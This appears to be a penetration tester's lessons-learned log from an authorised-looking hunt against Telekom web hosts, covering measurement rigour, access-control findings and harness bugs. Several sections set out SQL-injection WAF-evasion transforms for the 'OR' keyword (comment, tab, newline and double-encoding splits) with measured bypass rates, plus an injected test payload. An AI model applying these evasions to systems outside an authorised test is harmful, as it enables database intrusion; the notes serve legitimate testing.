"BYTES" FROM ONE READER AND **2 472 631** "BYTES" FROM ANOTHER**  --  **AND **THE TWO READERS **SENT THE
SAME URL**  --  **AND **THE TWO SHA-256 **WERE IDENTICAL**.**

**AND THE REASON:  **ONE READER DECODED THE RESPONSE TO TEXT AND MEASURED **CHARACTERS**,  **AND **THE
OTHER MEASURED **BYTES**  --  **AND **THE PAGE IS FULL OF **UTF-8** (umlauts, `ü`),  **SO **THE RATIO IS
ABOUT **8 : 1**.**

**AND THE RULE:  **MEASURE **BYTES** (`len(r.read())`) AND **COMPARE **HASHES**  --  **NOT LENGTHS**  --
**AND **A "CONTENT NEGOTIATION" FINDING **MUST BE PROVED WITH **A HASH DIFFERENCE**,  **BECAUSE **A
LENGTH DIFFERENCE CAN BE **A MEASUREMENT BUG**.**

**AND THE ONE REAL UA DIFFERENCE **THIS** ROUND FOUND,  **WHICH WAS **NOT** A VULNERABILITY**:  **AN
OLD-IE USER-AGENT GETS **A 45-BYTE PLAIN-TEXT** "Microsoft Internet Explorer is not supported."**  --  **AND
**THAT IS **A BROWSER GATE**,  **NOT **A CONTENT NEGOTIATION FLAW.**
---

### L-ASYMMETRY — WHEN ONE ROUTE IS OPEN AND EVERY SIBLING IS GATED, THE ASYMMETRY IS THE FINDING

**A DISCLOSURE FINDING IS STRONGEST WHEN IT IS AN **ASYMMETRY**:  **ONE** ROUTE ON AN API ANSWERS
**200** WITH DATA,  **AND EVERY** SIBLING ROUTE ON **THE SAME** API ANSWERS **401**.  **AND **THAT
ASYMMETRY **MUST BE MEASURED**,  **NOT CLAIMED**  --  **AND **THE MEASUREMENT IS CHEAP** (ONE GET PER
ROUTE)  --  **AND **THE PAYLOAD CLASS **MUST BE STATED HONESTLY**,  **BECAUSE **A DOCUMENTATION
DISCLOSURE AND **A DATA DISCLOSURE **ARE **DIFFERENT FINDINGS**  --  **AND **THE REPORT MUST NOT
INFLATE THE FIRST INTO THE SECOND.**

**THE MEASURED INSTANCE:  **ONE** ROUTE OF **THIRTY-THREE** ANSWERED WITH DATA** --  **THREE
MEGABYTES**,  **SEVEN** CATEGORIES,  **TWENTY-NINE** PAGES  --  **AND **ONE OF THOSE CATEGORIES WAS
TITLED, **BY THE APPLICATION ITSELF**, **"PART VI: ADMINISTRATION (Admin/Manager Only)"**,  **AND **EVERY
PAGE IN IT STATED **ITS OWN** `REQUIRED ROLE: Admin or Manager` **OR** `REQUIRED ROLE: Admin only`
**INSIDE THE TEXT THAT WAS BEING SERVED ANONYMOUSLY.**  **AND **THE FOURTEEN SIBLING ROUTES THAT
CARRY DATA ALL ANSWERED **401**.**

**AND THE HONESTY REQUIREMENT,  **WHICH IS **WHAT MAKES **THE** REPORT TRUSTWORTHY**:  **THE SCAN OF
THAT PAYLOAD FOUND **ZERO** BEARER TOKENS,  **ZERO** JWTs,  **ZERO** AWS KEYS,  **ZERO** CONNECTION
STRINGS,  **ZERO** REAL INTERNAL HOSTNAMES (THE DOCUMENT'S HOSTNAMES WERE **REDACTED PLACEHOLDERS**),
**AND ZERO** PERSONAL DATA**  --  **AND **SO **THE SEVERITY WAS **LOW-MEDIUM**  --  **AND **THE
BOUNDARY WAS PUT **IN THE REPORT'S OWN TABLE**,  **NOT** IN A PARAGRAPH **THAT** MIGHT **BE** SKIPPED.**

**AND THE GENERAL FORM:  **THE APPLICATION **KNOWS** WHICH OF ITS PAGES ARE ADMIN-ONLY**  --  **IT SAYS
SO IN THE TEXT**  --  **AND **AN ACCESS RULE **THAT IS WRITTEN INTO THE DOCUMENT AND NOT ENFORCED BY
THE SERVER IS **WORSE** THAN **NO** RULE AT ALL,  **BECAUSE **IT READS AS THOUGH IT IS PROTECTED.**

### L-WRITESIDE — PROBE THE WRITE WITH AN INVALID BODY, SO THE PERMISSION IS MEASURED WITHOUT A WRITE

**AN UNAUTHENTICATED READ AND AN UNAUTHENTICATED WRITE ARE **DIFFERENT FINDINGS**,  **AND **THE WRITE
SIDE MUST BE TESTED**  --  **AND **IT MUST BE TESTED **WITHOUT WRITING**  --  **AND **THE WAY IS
**ONE REQUEST WITH A DELIBERATELY INVALID BODY**:**

| the answer | the meaning |
|---|---|
| **`401`** or **`403`** | **the view is gated**  --  **and there is no anonymous defacement and no anonymous stored-XSS primitive** |
| **`400`** | **the view ACCEPTS the write**  --  **and nothing was created, because the body was invalid**  --  **and that is itself a finding** |
| **`2xx`** | **a real write happened**  --  **and the object is now in the system** |

**AND WHY THIS IS THE RIGHT PROBE RATHER THAN A VALID POST:  **A VALID POST **IS** A WRITE**  --  **AND
**THE OBJECT **MAY NOT BE DELETABLE BY THE TESTER** (THE DELETE IS AS OFTEN GATED TOO)  --  **AND **SO
**A VALID POST **CAN LEAVE A MARK** IN a production system**  --  **AND **AN INVALID BODY **MEASURES
THE PERMISSION**  --  **THE PERMISSION **IS **WHAT THE REPORT IS ABOUT**  --  **AND **THE OBJECT **IS
NOT.**

**AND THE MEASURED INSTANCE:  **THE READ WAS **3 MB** OF ADMIN-ORIENTED DOCUMENTATION**  --  **AND
WITHOUT **THE WRITE-SIDE** GATE **THE FINDING WOULD HAVE BEEN OVERSTATED**  --  **BECAUSE **AN
UNAUTHENTICATED READ OF **A PAGE-CREATION ENDPOINT** **LOOKS LIKE** THE PRECONDITION OF **A STORED
XSS**  --  **AND **IT WAS NOT**  --  **AND **ALL FOUR WRITE ROUTES ANSWERED **401**.**

### L-PERREQUESTUUID — A PER-REQUEST RANDOM VALUE IS NOT AN ORACLE

**BEFORE COMPARING TWO ANSWERS,  **STRIP EVERY PER-REQUEST RANDOM VALUE**  --  **A `challenge_token`,  **A
`request_id`,  **A `nonce`,  **A PER-REQUEST UUID.**  **IF ONE OF THEM SURVIVES INTO THE COMPARISON,
**WHAT YOU ARE MEASURING IS **THE SERVER'S RANDOMNESS**,  **NOT ITS BEHAVIOUR.**

**AND THE HUNT WAS **BURNED BY EXACTLY THIS** **TWICE** IN ONE SESSION:**
  * **ON **THE VEMA SUPABASE, **THE PASSWORD-GRANT ANSWERS **APPEARED** TO BE **THREE** DISTINCT
    ANSWERS** --  **AND **THE **ONLY** DIFFERENCE WAS **THE RANDOM `request_id`**  --  **AND **A
    PER-REQUEST UUID IS **NOT** AN ACCOUNT-EXISTENCE ORACLE.**
  * **ON **THE OTMS RECOVERY FLOW, **THE `challenge_token` IS **DIFFERENT ON EVERY REQUEST**  --  **AND
    **THE ACCOUNT-EXISTENCE QUESTION **WAS ANSWERED "NO"** ONLY BECAUSE **THE TOKEN WAS STRIPPED
    FIRST.**

**AND THE RULE:  **AN ORACLE IS **A DIFFERENCE IN **THE SEMANTICS**,  **NOT **A DIFFERENCE IN **THE
BYTES**  --  **AND **THE STRIPPING MUST BE **PART OF **THE HARNESS**,  **NOT **PART OF **THE
ANALYSIS**,  **BECAUSE **THE ANALYSIS IS **WHERE THE ERROR** GETS MISSED.**

### L-GENERATORTRUNCATION — A GENERATOR THAT TRUNCATES FROM ITS OWN MARKER DELETES EVERYTHING AFTER IT

**THE PATTERN THAT HAS NOW COST THE HUNT **THREE** SECTIONS **TWICE** AND **TWO** GATES **TWICE**:
```python
if MARK in s:
    s = s[:s.index(MARK)]          # **AND THIS DELETES EVERY SECTION AFTER IT**
s = s.rstrip("\n") + "\n\n" + add  # **AND PUTS ITS OWN AT THE END**
```
**AND **THE FIX **IS NOT** "BE CAREFUL"** --  **THE FIX **IS** A **VERIFIED SPAN**:  **REPLACE **ONLY**
**THE SECTION THE MARKER IDENTIFIES**,  **AND **ASSERT** THAT NOTHING UNEXPECTED FOLLOWS IT**  --  **AND
**IF THE ASSERTION FIRES,  **THE GENERATOR STOPS** INSTEAD OF WRITING.**

**AND THE MEASURED COST IN THIS SESSION:  **THE VALIDATION GENERATOR DELETED **GATE 24** AND
**GATE 25** --  **WHICH HAD **NO** GENERATOR OF **THEIR** OWN** --  **TWICE**,  **AND **THEY HAD TO BE
RECOVERED FROM **THE TRANSCRIPT**  --  **AND **THE RECOVERY TOOL IS **THE HUNT'S OWN**
`dt-skill-file-recovery` LESSON:  **THE TRANSCRIPT IS THE SOURCE OF TRUTH**,  **AND **A
`toolUseResult.originalFile` HOLDS **THE WHOLE FILE** AS IT WAS.**

**AND THE GENERAL FORM,  **WHICH IS **THE** RULE FOR **ANY** GENERATOR IN **ANY** HUNT**:  **A
GENERATOR MUST **NEVER** TOUCH **A SPAN IT DOES NOT OWN**,  **AND **THE SPAN **MUST BE VERIFIED**,
**AND **A BACKUP **MUST BE TAKEN BEFORE **THE FIRST** WRITE**  --  **AND **THE `.bak` FILE **MUST BE
**CHECKED FOR **THE CONTENT** THE FIX DEPENDS ON**,  **NOT JUST ITS SIZE**  --  **BECAUSE **A BACKUP
TAKEN **BEFORE **A FIX** IS **A REGRESSION**,  **AND **THIS SESSION'S BACKUP **WAS** ONE** --  **THE
`VALIDATION_2026-11-28.md.bak-lrender` FILE **WAS** **OLDER** THAN **THE TWO GATE ROWS' FIX**,  **AND
**RESTORING IT **ROLLED THE FIX BACK**  --  **AND **THE TABLE LINTER **CAUGHT IT**  --  **WHICH IS **THE
SECOND TIME IN **THIS** HUNT **THAT **THE LINTER WAS **THE **ONLY** THING THAT **CAUGHT **A
SILENT** REGRESSION**."

### L-DECLCOUPLE — THE APPLICATION'S OWN (ACTION, NAME) COUPLE IS A REAL PARAMETER PAIR

**THE CROSS PRODUCT OF **A HARVESTED** PATH LIST **AND **A HARVESTED** NAME LIST **IS NOT A PARAMETER
MAP**  --  **IT SENDS `?sysparm_query=` TO **A PATH THAT NEVER HAD IT**  --  **AND **THE APPLICATION'S
OWN **(ACTION, NAME)** COUPLE **IS **A REAL ONE**  --  **AND **IT IS **FREE**  --  **IT IS **THE FORM
THE PAGE RENDERS.**

**AND THE MEASURED PAYOFF:  **THE DECLARED COUPLE IS **WHAT FOUND **THE **REPORT-317** HOST**  --  **THE
HARVEST'S OWN PARAMETER VOCABULARY FLAGGED THE HOST AS **AN API**,  **AND **THE APPLICATION'S BUNDLE
NAMED **THE WHOLE ROUTE TABLE**,  **AND **THE DECLARED COUPLE **IS** WHAT THE FORM RENDERS**  --  **SO
**THE DECLARED PAIRS GO IN **FIRST**,  **AND **THEY GO IN **BEFORE** THE CROSS PRODUCT.**
### L-ORFAMILYGAP -- A BYPASS FAMILY THAT COVERS ONE OPERATOR LEAVES THE OTHER OPERATOR'S SHAPE BLIND

**THE SHAPE LADDER CARRIES THREE SHAPES:  **THE STRING-AND, THE NUMERIC-AND AND **THE STRING-OR**,
**AND THE STRING-OR IS **THE UNIVERSAL ONE**  --  **ON AN EXACT-MATCH LOOKUP IT MAKES THE FIRST HALF
RETURN EVERY ROW AND THE SECOND NONE,  **SO IT DIFFERENCES WHERE THE AND SHAPE CANNOT.**

**AND THE BYPASS FAMILY,  **ON THE MEASURED ESTATE**,  **COVERED **ONLY THE "AND"** OPERATOR:**
**THE WORD SPLIT `a/**/Nd`,  **THE TAB,  **THE NEWLINE AND THE DOUBLE-ENCODING**  --  **AND EVERY
ONE OF THEM SPLITS **THE WORD "AND"**  --  **AND NONE OF THEM TOUCHES THE WORD "OR".**

**AND THE CONSEQUENCE,  **MEASURED AND NOT ASSUMED:  **THE "OR"** SHAPE **WAS BLOCKED BY THE EDGE
ON **771** ROWS,  **AND ON **EVERY** ONE OF THOSE ROWS **IT WAS **NEVER RETRIED IN AN OBFUSCATED
FORM.**  **SO AN OR-BASED INJECTION **BEHIND** A WAF IS **INVISIBLE** TO EVERY SWEEP THAT HAS EVER
RUN ON THAT ESTATE**  --  **AND THE CLASS WAS CLOSED WITH A ZERO DIFFERENTIALS THAT DID NOT COVER
THE MOST UNIVERSAL SHAPE.**

**THE RULE,  **AND IT IS A COVERAGE RULE AND NOT A PAYLOAD RULE:**

> **THE BYPASS FAMILY MUST BE STATED **PER OPERATOR**,  **AND EVERY SHAPE IN THE LADDER MUST HAVE
> **AT LEAST ONE** OBFUSCATED FORM.**  **A FAMILY THAT SPLITS ONE KEYWORD LEAVES THE OTHER KEYWORD
> INTACT,  **AND AN INTACT KEYWORD IS THE WORD THE EDGE MATCHES.**

**AND THE CONSEQUENCE FOR THE RECORD:  **A CLASS THAT WAS CLOSED WITH A BYPASS FAMILY THAT DID NOT
COVER **ONE** OF THE LADDER'S SHAPES IS **NOT CLOSED**  --  **IT IS **PARTIALLY** CLOSED**,  **AND
THE RECORD MUST SAY WHICH SHAPE WAS BLIND.**  **THE HUNT'S OWN RULE IS ALREADY THERE IN A
DIFFERENT FORM:  **"A CLASS CLOSED ON GUESSED PARAMETER NAMES IS NOT CLOSED"**  --  **AND THIS IS
THE SAME CLASS ONE LEVEL UP:  **A CLASS CLOSED ON A PARTIAL **PAYLOAD** FAMILY IS NOT CLOSED.**

**AND THE FORMS THAT CLOSE IT:  **THE WORD SPLIT FOR **OR** IS `o/**/R`  --  **THE EDGE SEES
`o/**/R`,  **WHICH IS NOT THE WORD "OR",  **AND THE APPLICATION SEES `oR`.**  **AND THE SAME FOR THE
TAB, THE NEWLINE AND THE DOUBLE-ENCODING**  --  **AND EACH ONE CARRIES **ITS OWN** B HALF,  **BECAUSE
A DERIVED SECOND HALF IS A DEGENERATE PAIR THAT MANUFACTURES FALSE DIFFERENTIALS (L-DEGENERATEPAIR).**

---

### L-NAMECAP -- A CORPUS THAT CAPS THE PARAMETER NAMES PER HOST IS A CAPPED CLASS, AND THE CAP MUST BE REPORTED

**THE MEASURED CASE:  **THE MINER FOUND **1 334** PARAMETER NAMES ACROSS **50** HOSTS**  --  **THE
APPLICATION'S OWN NAMES,  **TAKEN FROM THE QUERY STRINGS IT WRITES,  **THE FORM INPUTS IT RENDERS
AND THE API-CLIENT CONFIG OBJECTS IN ITS OWN BUNDLES**  --  **AND THE CORPUS SENT **EIGHT** OF THEM
PER HOST.**  **SO **969** NAMES WERE **NEVER SENT**,  **ON **43** HOSTS**,  **AND ONE OF THEM WAS
HOSTED **27** NAMES AND ONLY **8** WENT OUT.**

**AND THE GENERAL RULE:  **THE COVERAGE OF A PARAMETER SWEEP MUST BE STATED AS
`(hosts, paths, parameters, names sent, names NEVER sent)`**  --  **AND A CAP IS NOT A COVERAGE
STATEMENT.  **A CLASS CLOSED ON **8** OF **27** NAMES IS NOT CLOSED;  **IT IS **PARTIALLY** CLOSED,
AND THE RECORD MUST SAY SO.**

**AND THE COST OF THE CAP IS **NOT** IN THE MISSED NAMES ALONE:  **THE **BINDING** OF A NAME TO A
PATH IS WHAT DECIDES WHETHER IT IS READ,  **AND A CAP ON THE NAMES PER HOST IS USUALLY A CAP ON
THE (HOST, PATH) COMBINATIONS TOO**  --  **SO THE CAP ALSO DROPS THE PAIRS.**

**AND THE FIX IS ONE LINE,  **AND IT IS NOT EXPENSIVE:  **THE CAP IS A BUDGET,  **SO SPEND THE
BUDGET WHERE IT PAYS:  **THE APPLICATION'S OWN (ACTION, NAME) COUPLE IS A REAL PAIR,  **AND IT IS
FREE,  **AND IT GOES IN FIRST**  --  **BEFORE THE CROSS PRODUCT**  --  **AND THE CROSS PRODUCT OF
A PATH LIST AND A NAME LIST SENDS `?sysparm_query=` TO **A PATH THAT NEVER HAD IT**  --  **WHICH
IS THE HUNT'S OWN MOST RECURRING IMPRECISION.**

**AND THE PRODUCT-SPECIFIC NAMES ARE **NOT** IN THE MINED LIST AT ALL:  **THE CLASSIC PRODUCT
PARAMETERS (`sysparm_query`, `jql`, `rest_route`, `s`) **LIVE IN THE SERVER'S CODE,  **NOT IN THE
CLIENT'S BUNDLE**,  **SO A MINED NAME LIST NEVER CONTAINS THEM.**  **AND A PRODUCT-SPECIFIC
PARAMETER IS A DIFFERENT CODE PATH:  **`?rest_route=/wp/v2/posts&search=<P>` AND `?s=<P>` DO NOT
REACH THE SAME QUERY BUILDER**  --  **SO SEND BOTH.**

---

### L-BUNDLESEAMWIDE -- THE BUNDLE-ONLY-HOST SEAM, RE-APPLIED ESTATE-WIDE, IS **CHEAP** AND IT IS **ONE** DISCOVERY SOURCE NO ENUMERATION REACHES

**THE SEAM:  **A MINER THAT EXTRACTED **PATHS** AND **PARAMETER NAMES** MISSES THE **HOST**  --
**AND AN API HOST THAT IS NAMED ONLY INSIDE ANOTHER HOST'S JAVASCRIPT IS ON NO SUBDOMAIN LIST,  **IS
IN NO RECON CORPUS,  **AND HAS NEVER BEEN PROBED.**

**AND THE ESTATE'S ENUMERATION CANNOT FIND IT EITHER:  **SUBFINDER AND THE CERTIFICATE TRANSPARENCY
LOGS FIND **NAMES**,  **AND AN API HOST NAMED ONLY INSIDE A BUNDLE IS NOT A NAME ANYWHERE ELSE.**

**AND THE COST OF THE WHOLE SWEEP IS **ONE PASS OVER THE LOCAL FILES**  --  **THE MINING IS LOCAL,
AND THE RESOLUTION AND THE PROBING COME LATER,  **AND ONLY FOR THE HOSTS THE PASS FINDS.**

**AND THE DIFF MUST BE AGAINST **THE SQLi CORPORA'S OWN HOST SETS**,  **NOT AGAINST A SUBDOMAIN
LIST**  --  **SO THE OUTPUT IS PRECISELY "THE HOSTS THAT WERE NEVER SQLi-PROBED"**,  **AND NOT
"THE HOSTS WE HAVE NEVER HEARD OF".**  **AND THE APEXES MUST BE FILTERED OUT:  **A BUNDLE
REFERENCES ITS OWN APEX ALL THE TIME,  **SO `www.telekom.de` AND `telekom.de` COME OUT OF THE
SEAM EVERY TIME,  **AND THEY ARE NOT NEW HOSTS.**

**AND THE MEASURED RESULT ON THIS ESTATE:  **409 JAVASCRIPT FILES READ,  **10 IN-SCOPE HOSTNAMES
MENTIONED INSIDE THEM,  **AND **9** OF THEM NEVER TOUCHED BY A SQLi TASK**  --  **AND EVERY ONE OF
THE **9** WAS **AN APEX OR AN ALREADY-KNOWN HOST**  --  **SO THE SEAM IS **A CLEAN NEGATIVE** FOR
THIS ESTATE **AT THIS CORPUS DEPTH.**  **AND A CLEAN NEGATIVE IS A RESULT:  **IT IS THE ONE
DISCOVERY SOURCE THAT WAS MEASURED AND FOUND EMPTY,  **AND THE NEXT SESSION DOES NOT RE-SPEND IT.**

---

### L-ORREACHED -- THE SHAPE THAT HAD NEVER BEEN TRIED WAS **REACHED**, AND THE ANSWER WAS CLEAN

**THE MEASURED RESULT,  **AND IT IS THE FIRST TIME THE "OR"** SHAPE WAS EVER SENT IN AN
OBFUSCATED FORM ON THIS ESTATE**:  **THE "OR"-FAMILY FORMS WERE SENT ON **968** ROWS OVER **54**
HOSTS,  **AND THE EDGE WAS EVADED ON **765** OF THEM**  --  **THE TAB-SPLIT ("o<TAB>R") REACHED THE
APPLICATION ON **522** ROWS,  **THE NEWLINE-SPLIT ("o<NL>R") ON **522**,  **THE WORD SPLIT
("o/**/R") ON **158**,  **THE DOUBLE-ENCODED OR ON **41**,  **AND THE CASE SPLIT ("oR") ON **9**.

**AND ON **EVERY** ONE OF THOSE ROWS THE PAIR CAME BACK CLEAN**  --  **"THE BODIES ARE IDENTICAL
ONCE THE ECHOED PAYLOAD IS REMOVED"**  --  **AND THE IMPACT TEST SPLIT THEM THREE WAYS:  **369** ON
A **LIVE SURFACE** (the bypass reached the application and the application answered),  **256** AT AN
**AUTH GATE** (the application answered **401** -- **so the parameter WAS NEVER READ**),  **AND 140**
ON AN **SPA SHELL** (the target path's response is byte-identical to the root's -- **so there was no
handler behind the path**).

**AND **ZERO** DIFFERENTIALS.**  **SO THE CLASS IS NOW CLOSED OVER THE MOST UNIVERSAL SHAPE,  **AND
THE CLOSURE IS A **MEASUREMENT** INSTEAD OF AN ASSUMPTION**  --  **AND **THAT IS THE WHOLE POINT
OF SENDING THE SHAPE AT ALL:  **A CLOSURE OVER A SHAPE THAT WAS NEVER SENT IS NOT A CLOSURE.**

**AND THE SECOND HALF,  **WHICH CORRECTS THE HUNT'S OWN GATE 25:  **THE WORD SPLIT IS **NOT** THE
FORM THAT WORKS FIRST,  **EVERY TIME**  --  **ON THIS ESTATE IT WAS **STILL-BLOCKED ON **804** OF
**963** ROWS**,  **WHILE THE TAB GOT THROUGH ON **517**.**  **SO THE RANKED ORDER OF THE TRANSFORMS
IS **THE TAB FIRST**,  **AND THE WORD SPLIT IS **NOT** AUTOMATICALLY FIRST**  --  **AND THE ORDER
MUST BE **MEASURED PER EDGE**,  **NOT CARRIED OVER FROM ANOTHER ESTATE.**

---

### L-CARRIERNOTREAD -- A CARRIER SWEEP IS A QUESTION ABOUT THE APPLICATION, AND ITS ANSWER IS A LIST OF NAMES

**THE MEASURED RESULT:  **THE HEADER, THE COOKIE AND THE PATH-SEGMENT CARRIERS WERE SENT ON **352**
ROWS OVER **61** HOSTS,  **AND EVERY SINGLE ONE OF THE EIGHT HEADERS AND EVERY ONE OF THE EIGHT
COOKIES CAME BACK **NOT-READ** --  **THE APPLICATION IGNORES THEM.**  **THE TWO EXCEPTIONS ARE NOT
EXCEPTIONS:  **`X-Requested-With` AND `X-Custom-Request-Id` CAME BACK **ECHO** --  **WHICH MEANS
THE CARRIER COMES BACK IN THE RESPONSE**  --  **SO IT REACHES **THE RESPONSE** AND NOT **A QUERY**,
**AND AN ECHO IS NOT A FINDING.**

**AND THE PATH SEGMENT:  **FOUR ROWS CAME BACK **READ-REFLECTED** (the segment value returns in the
400 body)  --  **AND THE CLOCK THROUGH THAT CARRIER RETURNED **NO-DELAY** (the margins were **-0.112 s**
AND **-0.012 s** against a **4 s** sleep)**  --  **SO THE SEGMENT REACHES THE RESPONSE AND NOT A
QUERY.**

**AND THE RULE:  **A CARRIER SWEEP PRODUCES **A LIST OF THE CARRIERS THE APPLICATION READS**,  **AND
THE LIST IS THE FINDING**  --  **AND IT IS OBTAINED BY **READING THE APPLICATION'S OWN BUNDLE**  --
**BECAUSE **THE BUNDLE NAMES THE HEADERS THE CLIENT SETS**  --  **AND THE MEASUREMENT CONFIRMS OR
CONTRADICTS IT.**  **AND THE FINDING WAS **A NEGATIVE**,  **AND A NEGATIVE LIST IS WORTH AS MUCH AS
A POSITIVE ONE:  **IT IS THE LIST OF THE CARRIERS THE NEXT SESSION DOES NOT RE-SEND.**

**AND THE CARRIER IS ALSO **NOT** A BYPASS:  **A PAYLOAD MOVED TO A DIFFERENT CARRIER IS **NOT** A
BYPASS OF THE QUERY-STRING FILTER**  --  **PUTTING IT IN X-Forwarded-For TAKES IT **OUT OF** THE
QUERY STRING,  **THE EDGE NEVER SAW IT,  **SO NOTHING WAS EVADED**  --  **IT IS A DIFFERENT CARRIER,
AND IT MATTERS **ONLY IF THE APPLICATION READS THAT CARRIER INTO A QUERY.**

---

### L-HARNESSHANG -- A SWEEP THAT HANGS ON ONE HOST WRITES NOTHING, UNLESS IT WRITES INCREMENTALLY

**THE MEASURED CASE:  **THE OR-FAMILY SWEEP WROTE **963** OF **968** ROWS TO A PARTS FILE,  **AND
THEN HUNG** --  **ONE HOST'S THREAD WAITING ON A SOCKET THAT NEVER ANSWERS**  --  **AND THE PROCESS
SAT THERE FOR **SIX HOURS**  **PRODUCING NOTHING**  --  **AND **A HARNESS THAT WRITES ONLY AT THE END
WRITES NOTHING AT ALL IF IT IS KILLED.**

**SO THE RULE HAS TWO HALVES:**
  1. **WRITE EVERY ROW TO THE PARTS FILE **AS IT IS MEASURED**,  **AND FLUSH IT**  --  **SO THE
     PARTS FILE IS THE RAW RECORD,  **AND A KILL COSTS THE LAST ROW AND NOT THE RUN.**
  2. **PUT A HARD TIMEOUT ON **EVERY** REQUEST,  **AND A HARD TIMEOUT ON **EVERY** THREAD**  --  **A
     THREAD THAT IS STILL ALIVE AFTER ITS BUDGET IS **NOT** A THREAD THAT WILL FINISH.**

**AND THE ASSEMBLY MUST READ **THE PARTS FILE**,  **NOT THE ROWS IN MEMORY**  --  **SO THE RESULT
FILE CAN BE REBUILT FROM THE PARTS AFTER A KILL,  **AND THE MISSING ROWS CAN BE MEASURED
SEPARATELY WITH A TIMEOUT**  --  **WHICH IS EXACTLY WHAT WAS DONE:  **THE **5** MISSING ROWS WERE
**ALL** ON **ONE** HOST (`unified.portal.cloud.telekom.net`),  **THEY WERE MEASURED,  **AND THE
RESULT FILE WAS ASSEMBLED FROM **963** PLUS **5** = **968** ROWS.**

**AND THE GENERAL FORM,  **WHICH THE HUNT ALREADY KNOWS IN ANOTHER SHAPE (L-PIPEDEADLOCK):  **A
PROCESS THAT IS ALIVE IS NOT A PROCESS THAT IS MAKING PROGRESS**  --  **AND THE TELL IS **THE PARTS
FILE STOPPING GROWING**  --  **AND THE FIX IS TO **MEASURE THE GROWTH**  --  **NOT TO WAIT.**
### L-MASKEDSELF -- THE SELF-SAME GATE MUST COMPARE **MASKED** BODIES, OR IT VOIDS EVERY SURFACE THAT CARRIES A CSP NONCE

**THE DEFECT,  **AND IT IS **A DEFECT IN THE GATE** AND NOT IN THE TARGET:  **THE SELF-SAME GATE
ANSWERS "DOES THE SAME PAYLOAD COME BACK THE SAME TWICE?"  --  **AND IT COMPARES **THE RAW
BYTES**.**  **AND A SURFACE THAT CARRIES A PER-REQUEST VALUE  --  **A CSP NONCE, A CSRF TOKEN, A
SESSION KEY**  --  **ANSWERS "NO" EVERY TIME**  --  **SO THE GATE VOIDS **EVERY** PAIR ON IT**  --  **EVEN
WHEN THE VALUE IS **PERFECTLY MASKABLE**  --  **EVEN THOUGH THE HARNESS ALREADY MASKS IT**  --  **AND
THE MASKING IS NEVER REACHED,  **BECAUSE THE GATE RUNS FIRST.**

**THE MEASURED CASE:  **`sporttickets.telekom.com` AT `/`  --  **A **LIVE** (200) **LOGIN FORM WITH
`username`, `password` AND `returnUrl`**  --  **AND THE PER-REQUEST VALUE IS A **CSP NONCE**:
`nonce="Gageh4Y9ucbmWpbOHlVLodw5S8W02Nv7ybtZ2RC9UvI="` AGAINST
`nonce="f/C/ykZXLBrclXMOwVPLBr5T0w43XjYzJOhdHrCfeVM="`  --  **29 DIFFERING REGIONS,  **ALL OF THEM
NONCES**  --  **AND THE VOID LEFT THE ROUND WAS **A VOID ON A LIVE SURFACE**,  **WHICH IS THE ONE KIND
OF VOID THAT MATTERS.**

**THE FIX IS **ONE LINE**  --  **AND IT IS THE SAME IDEA AS `L-NOISESLOT`:  **THE COMPARISON MUST BE
MADE **WHERE THE NOISE IS**,  **NOT ON THE RAW BYTES:**
```python
if mask(ba2) != mask(ba):      # **NOT** `if ba2 != ba`
    row['the_verdict'] = 'VOID-UNSTABLE'
```
**AND THE SAME FIX APPLIES TO **THE STABILITY GATE**,  **WHICH COMPARES THE TWO IDENTICAL CONTROLS.**

**AND THE DISCIPLINE THE FIX DOES **NOT** RELAX:  **ONE COOKIE JAR FOR THE WHOLE PROBE**  --  **A CSRF
TOKEN IS AN IDENTITY AND IT TRAVELS IN THE SESSION COOKIE** (L-CSRFSESSION)  --  **AND THE MASK IS
**CONTEXTUAL** (THE TOKEN AROUND THE VALUE),  **NOT A LIST OF VALUE SPELLINGS**  --  **AND THE NULL
CONTROL IS STILL THE DECIDER ON A REFLECTING SURFACE.**

**AND THE NULL CONTROL EARNED ITS PLACE IMMEDIATELY:  **THE `returnUrl` PARAMETER **CAME BACK AS A
DIFFERENTIAL**  --  **AND **THE NULL CONTROL CAME BACK **AS A DIFFERENTIAL TOO**  --  **BECAUSE THE
SURFACE **REFLECTS** THE PARAMETER**  --  **AND THE PROOF IS THE PAGE'S OWN FORM:**
`<form method="post" action="/?returnUrl=Sq7Z%27%20AND%20%271%27%3D%271">`  --  **THE ONLY DIFFERING
CHARACTER BETWEEN THE TWO HALVES WAS **'1'** AGAINST **'2'**,  **AND IT WAS **THE ECHO**  --  **SO TWO
TERMS WITH **THE SAME** SQL TRUTH VALUE MATCH **THE SAME** SET**  --  **AND THE PARAMETER IS **NOT**
INJECTABLE**  --  **AND THE CLOCK CONFIRMED IT:  **THE MARGIN WAS **-0.885 s** AGAINST A **4 s**
SLEEP.**

**AND THE GENERAL FORM:  **A VOID IS NOT A VERDICT,  **AND A VOID CAUSED BY **THE HARNESS** IS NOT A
VOID AT ALL**  --  **IT IS A DEFECT**  --  **AND THE TELL IS THE SAME ONE THE HUNT ALREADY HAS:
**THE SAME PAYLOAD CAME BACK WITH **THE SAME LENGTH** AND DIFFERENT CONTENT**  --  **AND **THAT** IS
THE SHAPE OF A MASKABLE PER-REQUEST VALUE**  --  **AND A MASKABLE VALUE IS NOT A SURFACE,  **IT IS A
NOISE.**  **SO:  **BEFORE A VOID IS ACCEPTED,  **ASK WHETHER THE MASK WAS APPLIED**  --  **AND IF IT
WAS NOT,  **THE VOID IS THE HARNESS'S,  **NOT THE TARGET'S.**

<!-- 2026-12 P1-PHASE PART-2 LESSONS -->

## The P1-phase lessons, part 2 (2026-12-01) -- the count, the owner, the library, the hosted UI

**The page size is not the count.** A list that answers with a `statistics` block
(`{"pageSize": 5}`) and a `next` link has given you **one page**. A filed report's "5 objects"
was the **default page size**; the paged read showed **21 objects across 15 other principals**,
which made the prior report's own "**the lists are empty**" disclaimer false -- and correcting a
filed report's premise is a finding.

**The ownership filter is a per-person lookup.** `?owner=<email>` returns **that person's**
objects; the controls are the attacker's own address (**0**) and an address that does not exist
(**0**). A real address returning rows is an account-existence oracle over the directory.

**The role name states the intended scope.** `ROLE_..._OWN_ADMIN` means own-scoped; if the list
endpoint returns other principals' objects anyway, the defect is that the endpoint does not apply
the scope the role already implies -- a one-line, precise fix.

**A parameter name found in JavaScript is not a parameter.** Measured false positives: `file` in
the `xlsx` writer and in **wow.js**, `device_id` in the **Countly SDK**, `xml`/`url` as **Vuetify**
component props. A candidate parameter counts only when it is tied to a **request construction**.

**A literal string check on an obfuscated bundle is a false negative.** Obfuscator-style bundles
hide the credential in a rotated string array + custom-alphabet base64 + RC4. Decode it -- that
decode *is* the proof that no secret is needed.

**An `app_key` is a public identifier, not a credential.** Issue the same request **with and
